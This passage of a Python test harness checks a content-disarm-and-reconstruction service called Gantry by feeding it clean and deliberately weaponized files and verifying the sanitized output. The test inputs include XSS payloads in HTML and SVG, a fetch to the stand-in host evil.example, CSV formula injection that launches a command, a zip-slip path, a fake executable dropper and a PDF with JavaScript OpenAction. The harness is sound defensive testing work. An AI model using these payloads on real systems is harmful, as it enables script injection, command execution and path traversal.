        errs.append(f"Missing sandboxed services in results: {missing}")

    # Clean up test submission so homelab DB stays tidy
    client.request_json("DELETE", f"/api/v4/submission/{sid}/")

    return CaseResult(
        name="live_seccomp_parser_pipeline",
        category="Pipeline",
        passed=len(errs) == 0,
        outcome_p1=f"score={sub.get('max_score', 0)}, svcs={len(ran_services)}",
        outcome_p2="-",
        ms_p1=ms,
        notes=[f"Executed under seccomp-bpf: {', '.join(sorted(required & ran_services))}"],
        errors=errs,
    )


def run_gauntlet(args: argparse.Namespace) -> int:
    client = GantryClient(args.url, api_key=args.api_key)
    if not args.api_key:
        user = args.user or os.environ.get("GANTRY_USER", "admin")
        pw = args.password or os.environ.get("GANTRY_PASSWORD", "")
        if not pw:
            print("ERROR: Provide --api-key (GANTRY_API_KEY) or --password (GANTRY_PASSWORD)", file=sys.stderr)
            return 2
        client.login(user, pw)

    # Check system status + sandbox mode first
    st_sys, sys_resp = client.request_json("GET", "/api/v4/system/status/")
    sys_info = sys_resp.get("api_response", {}) if st_sys == 200 else {}
    print(f"Target:       {args.url}")
    print(f"Version:      {sys_info.get('version', 'unknown')}")
    print(f"Sandbox mode: {sys_info.get('sandbox_mode', 'unknown')} (seccomp={sys_info.get('seccomp_supported')})")
    print(
        f"Local verifiers: PIL={HAS_PIL} openpyxl={HAS_OPENPYXL} "
        f"soffice={HAS_SOFFICE} pdfinfo={HAS_PDFINFO} pdftoppm={HAS_PDFTOPPM} unzip={HAS_UNZIP}"
    )
    print("-" * 100)

    results: list[CaseResult] = []
    with tempfile.TemporaryDirectory(prefix="gantry_gauntlet_") as tmp_str:
        tmp = Path(tmp_str)
        office_files = build_real_office_files(tmp)
        image_files = make_test_images(tmp)

        # Helper to run Pass 1 + Pass 2 + independent verifier
        def test_cdr_case(
            name: str,
            category: str,
            filename: str,
            raw: bytes,
            expected_outcomes: set[str],
            verifier: Optional[Callable[[bytes, dict, Path], tuple[Optional[float], list[str]]]] = None,
            check_pass2: bool = True,
            policy: str = "default",
        ) -> None:
            st1, resp1, san1, ms1 = client.cdr_protect(raw, filename, policy=policy)
            rep1 = resp1.get("report", {})
            outcome1 = rep1.get("outcome", f"http_{st1}")
            errs: list[str] = []
            notes: list[str] = []
            vis_sim: Optional[float] = None

            if st1 != 200:
                errs.append(f"Pass 1 HTTP {st1}: {resp1}")
            elif outcome1 not in expected_outcomes:
                issues = [i.get("description", i.get("code")) for i in rep1.get("issue_items", [])]
                errs.append(f"Pass 1 expected {sorted(expected_outcomes)}, got '{outcome1}' (issues={issues})")

            san_count = len(rep1.get("sanitisation_items", []))
            rem_count = len(rep1.get("remedy_items", []))
            if san_count or rem_count:
                notes.append(f"p1: {san_count} sanitised, {rem_count} remedied")

            outcome2 = "-"
            if not errs and outcome1 in ("clean", "sanitised"):
                if san1 is None or len(san1) == 0:
                    errs.append("Pass 1 returned empty sanitized_base64 despite clean/sanitised outcome")
                else:
                    case_dir = tmp / re.sub(r"[^a-zA-Z0-9_.-]", "_", name)
                    case_dir.mkdir(parents=True, exist_ok=True)
                    if verifier:
                        try:
                            vis_sim, v_notes = verifier(san1, rep1, case_dir)
                            notes.extend(v_notes)
                        except Exception as ve:
                            errs.append(f"Independent verifier failed: {ve}")

                    if check_pass2:
                        p2_name = rep1.get("sanitized_filename") or filename
                        st2, resp2, _, _ = client.cdr_protect(san1, p2_name, policy=policy)
                        rep2 = resp2.get("report", {})
                        outcome2 = rep2.get("outcome", f"http_{st2}")
                        if st2 != 200 or outcome2 != "clean":
                            p2_items = [
                                f"{i.get('code')}:{i.get('description')}"
                                for i in (
                                    rep2.get("sanitisation_items", [])
                                    + rep2.get("remedy_items", [])
                                    + rep2.get("issue_items", [])
                                )
                            ]
                            errs.append(f"Pass 2 idempotency failed: outcome='{outcome2}' items={p2_items[:4]}")

            results.append(CaseResult(name, category, len(errs) == 0, outcome1, outcome2, ms1, vis_sim, notes, errs))

        # --- 1. Real LibreOffice PDF + Weaponized PDF ---
        if "real_libreoffice_clean.pdf" in office_files:
            orig_pdf = office_files["real_libreoffice_clean.pdf"]

            def verify_clean_pdf(san: bytes, rep: dict, cdir: Path) -> tuple[Optional[float], list[str]]:
                o_p = cdir / "orig.pdf"
                s_p = cdir / "san.pdf"
                o_p.write_bytes(orig_pdf)
                s_p.write_bytes(san)
                n_orig = pdf_page_count(o_p)
                n_san = pdf_page_count(s_p)
                assert n_orig == n_san and n_san >= 1, f"Page count mismatch: {n_orig} vs {n_san}"
                sim = None
                p_o = render_pdf_first_page(o_p, cdir / "orig_pg")
                p_s = render_pdf_first_page(s_p, cdir / "san_pg")
                if p_o and p_s:
                    sim = image_similarity_pct(p_o, p_s)
                    assert sim >= 95.0, f"PDF visual similarity too low: {sim:.2f}%"
                return sim, [f"pdfinfo={n_san}p"]

            test_cdr_case(
                "real_libreoffice_clean.pdf", "PDF", "executive_brief.pdf", orig_pdf,
                {"clean", "sanitised"}, verify_clean_pdf,
            )

        weap_pdf = office_files["real_libreoffice_weaponized.pdf"]

        def verify_weap_pdf(san: bytes, rep: dict, cdir: Path) -> tuple[Optional[float], list[str]]:
            s_p = cdir / "san.pdf"
            s_p.write_bytes(san)
            for forbidden in [b"/JavaScript", b"/OpenAction", b"GANTRY_CANARY_JS", b"TRAILING_POLYGLOT_CANARY"]:
                assert forbidden not in san, f"Rebuilt PDF still contains {forbidden!r}"
            n_san = pdf_page_count(s_p)
            assert n_san == -1 or n_san >= 1, f"Invalid rebuilt PDF page count: {n_san}"
            sim = None
            if "real_libreoffice_clean.pdf" in office_files:
                o_p = cdir / "orig.pdf"
                o_p.write_bytes(office_files["real_libreoffice_clean.pdf"])
                p_o = render_pdf_first_page(o_p, cdir / "orig_pg")
                p_s = render_pdf_first_page(s_p, cdir / "san_pg")
                if p_o and p_s:
                    sim = image_similarity_pct(p_o, p_s)
                    assert sim >= 95.0, f"Weaponized PDF visual fidelity dropped: {sim:.2f}%"
            return sim, [f"pdfinfo={n_san}p, JS/OpenAction/polyglot stripped"]

        test_cdr_case(
            "real_weaponized.pdf", "PDF", "weaponized_brief.pdf", weap_pdf,
            {"sanitised"}, verify_weap_pdf,
        )

        # --- 2. Real LibreOffice DOCX + Weaponized DOCM ---
        if "real_libreoffice_clean.docx" in office_files:
            orig_docx = office_files["real_libreoffice_clean.docx"]

            def verify_docx(san: bytes, rep: dict, cdir: Path, is_weaponized: bool) -> tuple[Optional[float], list[str]]:
                names = check_zip_valid(san)
                for bad in ["word/vbaProject.bin", "word/embeddings/oleObject1.bin", "word/activeX/activeX1.xml", "customXml/item1.xml"]:
                    assert bad not in names, f"Rebuilt DOCX still contains {bad}"
                with zipfile.ZipFile(io.BytesIO(san), "r") as zf:
                    doc_xml = zf.read("word/document.xml").decode("utf-8", errors="replace")
                    assert "DDEAUTO" not in doc_xml, "DDEAUTO survived CDR!"
                    assert "Gantry Real-World CDR Verification Brief" in doc_xml, "Body text lost during rebuild!"
                    if "word/_rels/settings.xml.rels" in names:
                        rels = zf.read("word/_rels/settings.xml.rels").decode("utf-8", errors="replace")
                        assert "evil.example" not in rels, "External template link survived CDR!"
                if is_weaponized:
                    assert rep.get("sanitized_filename", "").endswith(".docx"), (
                        f"Expected .docm downgrade to .docx, got {rep.get('sanitized_filename')}"
                    )
                sim = None
                if HAS_SOFFICE:
                    o_d = cdir / "orig.docx"
                    s_d = cdir / "san.docx"
                    o_d.write_bytes(orig_docx)
                    s_d.write_bytes(san)
                    o_pdf = soffice_convert(o_d, "pdf", cdir / "o_out" if (cdir / "o_out").mkdir(exist_ok=True) or True else cdir)
                    s_pdf = soffice_convert(s_d, "pdf", cdir / "s_out" if (cdir / "s_out").mkdir(exist_ok=True) or True else cdir)
                    p_o = render_pdf_first_page(o_pdf, cdir / "o_pg")
                    p_s = render_pdf_first_page(s_pdf, cdir / "s_pg")
                    if p_o and p_s:
                        sim = image_similarity_pct(p_o, p_s)
                        assert sim >= 95.0, f"DOCX visual similarity dropped: {sim:.2f}%"
                return sim, [f"unzip OK, soffice render OK ({len(names)} parts)"]

            test_cdr_case(
                "real_libreoffice_clean.docx", "OOXML", "executive_brief.docx", orig_docx,
                {"clean", "sanitised"}, lambda s, r, d: verify_docx(s, r, d, False),
            )
            test_cdr_case(
                "real_weaponized.docm", "OOXML", "executive_brief.docm",
                office_files["real_libreoffice_weaponized.docm"],
                {"sanitised"}, lambda s, r, d: verify_docx(s, r, d, True),
            )

        # --- 3. Real openpyxl XLSX + Weaponized XLSM ---
        if "real_openpyxl_clean.xlsx" in office_files:
            def verify_xlsx(san: bytes, rep: dict, cdir: Path, is_weaponized: bool) -> tuple[Optional[float], list[str]]:
                names = check_zip_valid(san)
                for bad in ["xl/vbaProject.bin", "xl/externalLinks/externalLink1.xml", "customXml/item1.xml"]:
                    assert bad not in names, f"Rebuilt XLSX still contains {bad}"
                if is_weaponized:
                    assert rep.get("sanitized_filename", "").endswith(".xlsx"), (
                        f"Expected .xlsm downgrade to .xlsx, got {rep.get('sanitized_filename')}"
                    )
                if HAS_OPENPYXL:
                    wb = openpyxl.load_workbook(io.BytesIO(san), data_only=False)
                    ws = wb["Quarterly Budget"]
                    assert ws["A2"].value == "Cyber Security", f"Cell A2 corrupted: {ws['A2'].value}"
                    assert ws["B2"].value == 250000, f"Cell B2 corrupted: {ws['B2'].value}"
                    assert ws["B4"].value == "=SUM(B2:B3)", f"Formula B4 corrupted: {ws['B4'].value}"
                return None, ["unzip OK, openpyxl load & formula =SUM(B2:B3) intact"]

            test_cdr_case(
                "real_openpyxl_clean.xlsx", "OOXML", "budget.xlsx",
                office_files["real_openpyxl_clean.xlsx"],
                {"clean", "sanitised"}, lambda s, r, d: verify_xlsx(s, r, d, False),
            )
            test_cdr_case(
                "real_openpyxl_weaponized.xlsm", "OOXML", "budget.xlsm",
                office_files["real_openpyxl_weaponized.xlsm"],
                {"sanitised"}, lambda s, r, d: verify_xlsx(s, r, d, True),
            )

        # --- 4. Real ODT + Weaponized ODT ---
        if "real_libreoffice_weaponized.odt" in office_files:
            def verify_odt(san: bytes, rep: dict, cdir: Path) -> tuple[Optional[float], list[str]]:
                names = check_zip_valid(san)
                assert not any(n.startswith("Basic/") for n in names), "ODT Basic/ macro survived!"
                assert not any(n.startswith("Configurations2/") for n in names), "ODT Configurations2/ survived!"
                if HAS_SOFFICE:
                    s_odt = cdir / "san.odt"
                    s_odt.write_bytes(san)
                    soffice_convert(s_odt, "pdf", cdir)
                return None, ["unzip OK, soffice render OK, Basic/ stripped"]

            test_cdr_case(
                "real_weaponized.odt", "ODF", "executive_brief.odt",
                office_files["real_libreoffice_weaponized.odt"],
                {"sanitised"}, verify_odt,
            )

        # --- 5. Real Images (JPEG EXIF+GPS+Orientation=6, RGBA PNG, Animated GIF, BMP, WebP) ---
        if "photo_exif_gps_orient6.jpg" in image_files:
            orig_jpg = image_files["photo_exif_gps_orient6.jpg"]

            def verify_jpeg(san: bytes, rep: dict, cdir: Path) -> tuple[Optional[float], list[str]]:
                assert b"CanaryPhone" not in san and b"EXIF_SOFTWARE_META" not in san, "EXIF/COM survived!"
                with Image.open(io.BytesIO(san)) as im:
                    im.verify()
                with Image.open(io.BytesIO(san)) as im:
                    assert len(im.getexif()) == 0, f"EXIF tags remained: {dict(im.getexif())}"
                    w, h = im.size
                    assert (w, h) == (160, 240), f"EXIF Orientation=6 was not baked into upright pixels: got {w}x{h}, expected 160x240"
                    # Top-right corner after 90 CW rotation of red top-bar should be red!
                    r, g, b = im.convert("RGB").getpixel((150, 20))
                    assert r > 150 and g < 90 and b < 90, f"Rotated pixel color mismatch at (150,20): {(r, g, b)}"
                return None, [f"PIL.verify OK, 0 EXIF/GPS/COM, baked upright {w}x{h} (from 240x160+orient6)"]

            test_cdr_case(
                "photo_exif_gps_orient6.jpg", "Image", "photo_exif_gps_orient6.jpg", orig_jpg,
                {"sanitised"}, verify_jpeg,
            )

        if "transparent_meta.png" in image_files:
            def verify_png(san: bytes, rep: dict, cdir: Path) -> tuple[Optional[float], list[str]]:
                assert b"PNG_AUTHOR_METADATA_CANARY" not in san, "PNG tEXt metadata survived!"
                with Image.open(io.BytesIO(san)) as im:
                    im.verify()
                with Image.open(io.BytesIO(san)) as im:
                    assert im.mode == "RGBA", f"Expected RGBA preserved, got {im.mode}"
                    assert im.size == (180, 120)
                return None, ["PIL.verify OK, RGBA preserved, tEXt stripped"]

            test_cdr_case(
                "transparent_meta.png", "Image", "transparent_meta.png",
                image_files["transparent_meta.png"], {"sanitised", "clean"}, verify_png,
            )

        if "animated_meta.gif" in image_files:
            def verify_gif(san: bytes, rep: dict, cdir: Path) -> tuple[Optional[float], list[str]]:
                assert b"GIF_COMMENT_CANARY" not in san, "GIF comment survived!"
                with Image.open(io.BytesIO(san)) as im:
                    im.verify()
                return None, ["PIL.verify OK, comment stripped"]

            test_cdr_case(
                "animated_meta.gif", "Image", "animated_meta.gif",
                image_files["animated_meta.gif"], {"sanitised", "clean"}, verify_gif,
            )

        for img_name in ("diagram.bmp", "banner.webp"):
            if img_name in image_files:
                def make_img_v(orig_b: bytes) -> Callable[[bytes, dict, Path], tuple[Optional[float], list[str]]]:
                    def _v(san: bytes, rep: dict, cdir: Path) -> tuple[Optional[float], list[str]]:
                        with Image.open(io.BytesIO(san)) as im:
                            im.verify()
                        o_p = cdir / "o.img"
                        s_p = cdir / "s.img"
                        o_p.write_bytes(orig_b)
                        s_p.write_bytes(san)
                        sim = image_similarity_pct(o_p, s_p)
                        assert sim >= 95.0, f"Image visual similarity dropped: {sim:.2f}%"
                        return sim, ["PIL.verify OK"]
                    return _v

                test_cdr_case(
                    img_name, "Image", img_name, image_files[img_name],
                    {"clean", "sanitised"}, make_img_v(image_files[img_name]),
                )

        # --- 6. HTML, SVG, CSV, RTF, EML ---
        weap_html = (
            b'<!doctype html><html><body><h1>Quarterly Report</h1>'
            b'<p onclick="evil()">Revenue increased 12%.</p>'
            b'<a href="javascript:alert(1)">Bad link</a>'
            b'<iframe srcdoc="<script>alert(2)</script>"></iframe>'
            b'<script>fetch("https://evil.example")</script></body></html>'
        )

        def verify_html(san: bytes, rep: dict, cdir: Path) -> tuple[Optional[float], list[str]]:
            sc = ActiveHtmlScanner()
            sc.feed(san.decode("utf-8", errors="replace"))
            assert not sc.bad_hits, f"Active HTML constructs survived: {sc.bad_hits}"
            joined = " ".join(sc.text_chunks)
            assert "Quarterly Report" in joined and "Revenue increased 12%." in joined, "Safe text lost!"
            return None, ["HTMLParser: 0 active tags/attrs/URIs, safe text intact"]

        test_cdr_case("weaponized_page.html", "Web", "report.html", weap_html, {"sanitised"}, verify_html)

        weap_svg = (
            b'<?xml version="1.0" encoding="UTF-8"?>'
            b'<svg xmlns="http://www.w3.org/2000/svg" width="200" height="100" onload="alert(1)">'
            b'<rect x="10" y="10" width="180" height="80" fill="#1e40af"/>'
            b'<script>alert("SVG_XSS")</script>'
            b'<foreignObject><body xmlns="http://www.w3.org/1999/xhtml"><script>alert(2)</script></body></foreignObject>'
            b'<animate attributeName="x" from="0" to="100" dur="1s"/></svg>'
        )

        def verify_svg(san: bytes, rep: dict, cdir: Path) -> tuple[Optional[float], list[str]]:
            root = ET.fromstring(san)
            sc = ActiveHtmlScanner()
            sc.feed(san.decode("utf-8", errors="replace"))
            assert not sc.bad_hits, f"Active SVG constructs survived: {sc.bad_hits}"
            assert any(el.tag.endswith("rect") for el in root.iter()), "SVG <rect> geometry lost!"
            return None, ["XML valid, <rect> intact, 0 script/onload/SMIL/foreignObject"]

        test_cdr_case("weaponized_diagram.svg", "Web", "diagram.svg", weap_svg, {"sanitised"}, verify_svg)

        weap_csv = b"user,formula,notes\nalice,=CMD|' /C calc'!A0,normal\nbob,+2+3,ok\n"

        def verify_csv(san: bytes, rep: dict, cdir: Path) -> tuple[Optional[float], list[str]]:
            txt = san.decode("utf-8")
            assert "alice" in txt and "bob" in txt, "CSV rows lost!"
            assert ",=CMD" not in txt and ",+2+3" not in txt, f"CSV formula survived: {txt}"
            return None, ["Formulas neutralized, safe rows preserved"]

        test_cdr_case("weaponized_export.csv", "Data", "export.csv", weap_csv, {"sanitised"}, verify_csv)

        weap_rtf = (
            b"{\\rtf1\\ansi{\\fonttbl\\f0 Helvetica;}"
            b"Gantry RTF fidelity text."
            b"{\\object\\objautlink{\\*\\objclass Excel.Sheet.8}{\\*\\objdata 0105000002000000}}"
            b"{\\*\\datastore deadbeef}"
            b"}"
        )

        def verify_rtf(san: bytes, rep: dict, cdir: Path) -> tuple[Optional[float], list[str]]:
            txt = san.decode("latin1")
            assert "Gantry RTF fidelity text." in txt, "RTF text lost!"
            assert "\\objautlink" not in txt and "\\datastore" not in txt, "Active RTF groups survived!"
            return None, ["Active RTF groups stripped, text intact"]

        test_cdr_case("weaponized_memo.rtf", "Document", "memo.rtf", weap_rtf, {"sanitised"}, verify_rtf)

        # Real multipart EML with weaponized HTML body + weaponized PDF attachment
        msg = email.mime.multipart.MIMEMultipart("mixed")
        msg["From"] = "sender@example.com"
        msg["To"] = "analyst@gantry.local"
        msg["Subject"] = "Q4 Executive Pack"
        msg.attach(email.mime.text.MIMEText("<html><body><p>See attached report.</p><script>alert(1)</script></body></html>", "html"))
        att = email.mime.application.MIMEApplication(weap_pdf, _subtype="pdf")
        att.add_header("Content-Disposition", "attachment", filename="attached_brief.pdf")
        msg.attach(att)
        weap_eml = msg.as_bytes()

        def verify_eml(san: bytes, rep: dict, cdir: Path) -> tuple[Optional[float], list[str]]:
            parsed = email.parser.BytesParser().parsebytes(san)
            assert parsed["Subject"] == "Q4 Executive Pack", "EML Subject corrupted!"
            assert b"<script" not in san.lower(), "HTML <script> survived in EML!"
            assert b"GANTRY_CANARY_JS" not in san, "PDF JS inside EML attachment survived!"
            return None, ["MIME parsed OK, HTML body + PDF attachment recursively disarmed"]

        test_cdr_case("weaponized_email.eml", "Email", "pack.eml", weap_eml, {"sanitised"}, verify_eml)

        # --- 7. Recursive Nested ZIP Archive ---
        inner_zip = io.BytesIO()
        with zipfile.ZipFile(inner_zip, "w", compression=zipfile.ZIP_DEFLATED) as iz:
            iz.writestr("nested_page.html", weap_html)
            if "real_libreoffice_weaponized.docm" in office_files:
                iz.writestr("nested_doc.docm", office_files["real_libreoffice_weaponized.docm"])
        outer_zip = io.BytesIO()
        with zipfile.ZipFile(outer_zip, "w", compression=zipfile.ZIP_DEFLATED) as oz:
            oz.writestr("inner.zip", inner_zip.getvalue())
            oz.writestr("dropper.exe", b"MZ" + b"\x90" * 128)
            oz.writestr("../../evil_zipslip.txt", b"escape attempt")
            oz.writestr("brief.pdf", weap_pdf)

        def verify_nested_zip(san: bytes, rep: dict, cdir: Path) -> tuple[Optional[float], list[str]]:
            names = check_zip_valid(san)
            assert not any(".." in n or n.startswith("/") for n in names), f"Zip-Slip survived: {names}"
            assert "dropper.exe" not in names, f"Executable survived: {names}"
            with zipfile.ZipFile(io.BytesIO(san), "r") as zf:
                assert b"GANTRY_CANARY_JS" not in zf.read("brief.pdf"), "PDF JS inside ZIP survived!"
                iz_bytes = zf.read("inner.zip")
                iz_names = check_zip_valid(iz_bytes)
                with zipfile.ZipFile(io.BytesIO(iz_bytes), "r") as izf:
                    assert b"<script" not in izf.read("nested_page.html").lower(), "Nested HTML script survived!"
                    assert not any(n.endswith(".docm") for n in iz_names), f"Nested .docm not downgraded: {iz_names}"
            return None, [f"Outer & inner ZIPs valid, Zip-Slip & .exe stripped, nested PDF/HTML/DOCM disarmed"]

        test_cdr_case("recursive_nested.zip", "Archive", "bundle.zip", outer_zip.getvalue(), {"sanitised"}, verify_nested_zip)

        # --- 8. Fail-Closed Adversarial Edge Cases (MUST be `disallowed`) ---
        test_cdr_case("encrypted_pdf_fail_closed", "FailClosed", "locked.pdf", build_encrypted_pdf(), {"disallowed"}, check_pass2=False)
        test_cdr_case(
            "corrupt_pdf_fail_closed", "FailClosed", "broken.pdf",
            b"%PDF-1.7\n1 0 obj\n<< /OpenAction << /S /JavaScript /JS (alert(1)) >> >>\nendobj\n%%EOF",
            {"disallowed"}, check_pass2=False,
        )
        if "jpeg_zip_polyglot.jpg" in image_files:
            test_cdr_case(
                "jpeg_zip_polyglot_fail_closed", "FailClosed", "polyglot.jpg",
                image_files["jpeg_zip_polyglot.jpg"], {"disallowed"}, check_pass2=False,
            )
        if "jpeg_script_polyglot.jpg" in image_files:
            test_cdr_case(
                "jpeg_script_polyglot_fail_closed", "FailClosed", "xss_polyglot.jpg",
                image_files["jpeg_script_polyglot.jpg"], {"disallowed"}, check_pass2=False,
            )
        if "png_script_polyglot.png" in image_files:
            test_cdr_case(
                "png_script_polyglot_fail_closed", "FailClosed", "xss_polyglot.png",
                image_files["png_script_polyglot.png"], {"disallowed"}, check_pass2=False,
            )
        # Multi-EOCD ZIP cloaking attack
        tiny_zip = io.BytesIO()
        with zipfile.ZipFile(tiny_zip, "w") as zf:
            zf.writestr("a.txt", b"hello")
        multi_eocd = tiny_zip.getvalue() + b"PK\x05\x06" + b"\x00" * 18
        test_cdr_case("multi_eocd_zip_fail_closed", "FailClosed", "cloak.zip", multi_eocd, {"disallowed"}, check_pass2=False)
        test_cdr_case(
            "corrupt_png_fail_closed", "FailClosed", "corrupt.png",
            b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x10BROKEN",
            {"disallowed"}, check_pass2=False,
        )

        # --- 9. Optional User-Supplied Real-World Corpus (`--corpus-dir`) ---
        if args.corpus_dir:
            cpath = Path(args.corpus_dir).expanduser()
            for f in sorted(cpath.rglob("*")):
                if not f.is_file() or f.name.startswith("."):
                    continue
                raw = f.read_bytes()
                if not raw or len(raw) > 50 * 1024 * 1024:
                    continue
                test_cdr_case(
                    f"corpus:{f.name}", "Corpus", f.name, raw,
                    {"clean", "sanitised", "disallowed"}, check_pass2=True,
                )

    # --- 10. Live ICAP & Live seccomp-bpf Parser-Worker Pipeline ---
    if args.icap_host:
        results.extend(verify_live_icap(args.icap_host, args.icap_port))
    if not args.skip_pipeline:
        results.append(verify_live_parser_pipeline(client))

    # Print formatted scorecard
    passed = sum(1 for r in results if r.passed)
    failed = len(results) - passed
    print(f"{'CASE':<36} {'CAT':<10} {'PASS1':<18} {'PASS2':<8} {'MS':>7} {'VIS%':>7}  STATUS / NOTES")
    print("-" * 118)
    for r in results:
        status = "PASS" if r.passed else "FAIL"
        vis = f"{r.visual_sim:6.2f}%" if r.visual_sim is not None else "      -"
        detail = "; ".join(r.errors if r.errors else r.notes)
        print(f"{r.name:<36} {r.category:<10} {r.outcome_p1:<18} {r.outcome_p2:<8} {r.ms_p1:7.1f} {vis}  [{status}] {detail}")
    print("-" * 118)
    print(f"TOTAL: {passed}/{len(results)} passed, {failed} failed")

    if args.json_out:
        Path(args.json_out).write_text(
            json.dumps([r.__dict__ for r in results], indent=2), encoding="utf-8"
        )
    return 0 if failed == 0 else 1


def main() -> int:
    ap = argparse.ArgumentParser(description="Gantry Real-World CDR & Sandbox Verification Gauntlet")
    ap.add_argument("--url", default="http://127.0.0.1:8080", help="Gantry base URL")
    ap.add_argument("--user", default=None, help="Username (default: GANTRY_USER or admin)")
    ap.add_argument("--password", default=None, help="Password (default: GANTRY_PASSWORD env)")
    ap.add_argument("--api-key", default=os.environ.get("GANTRY_API_KEY"), help="Bearer API key (GANTRY_API_KEY)")
    ap.add_argument("--icap-host", default=None, help="Optional ICAP host to test live RESPMOD")
    ap.add_argument("--icap-port", type=int, default=1344, help="ICAP TCP port (default: 1344)")
    ap.add_argument("--corpus-dir", default=None, help="Optional folder of real-world files to test")
    ap.add_argument("--skip-pipeline", action="store_true", help="Skip /api/v4/submit/ parser-worker test")
    ap.add_argument("--json-out", default=None, help="Optional path to write JSON scorecard")
    return run_gauntlet(ap.parse_args())


if __name__ == "__main__":
    raise SystemExit(main())
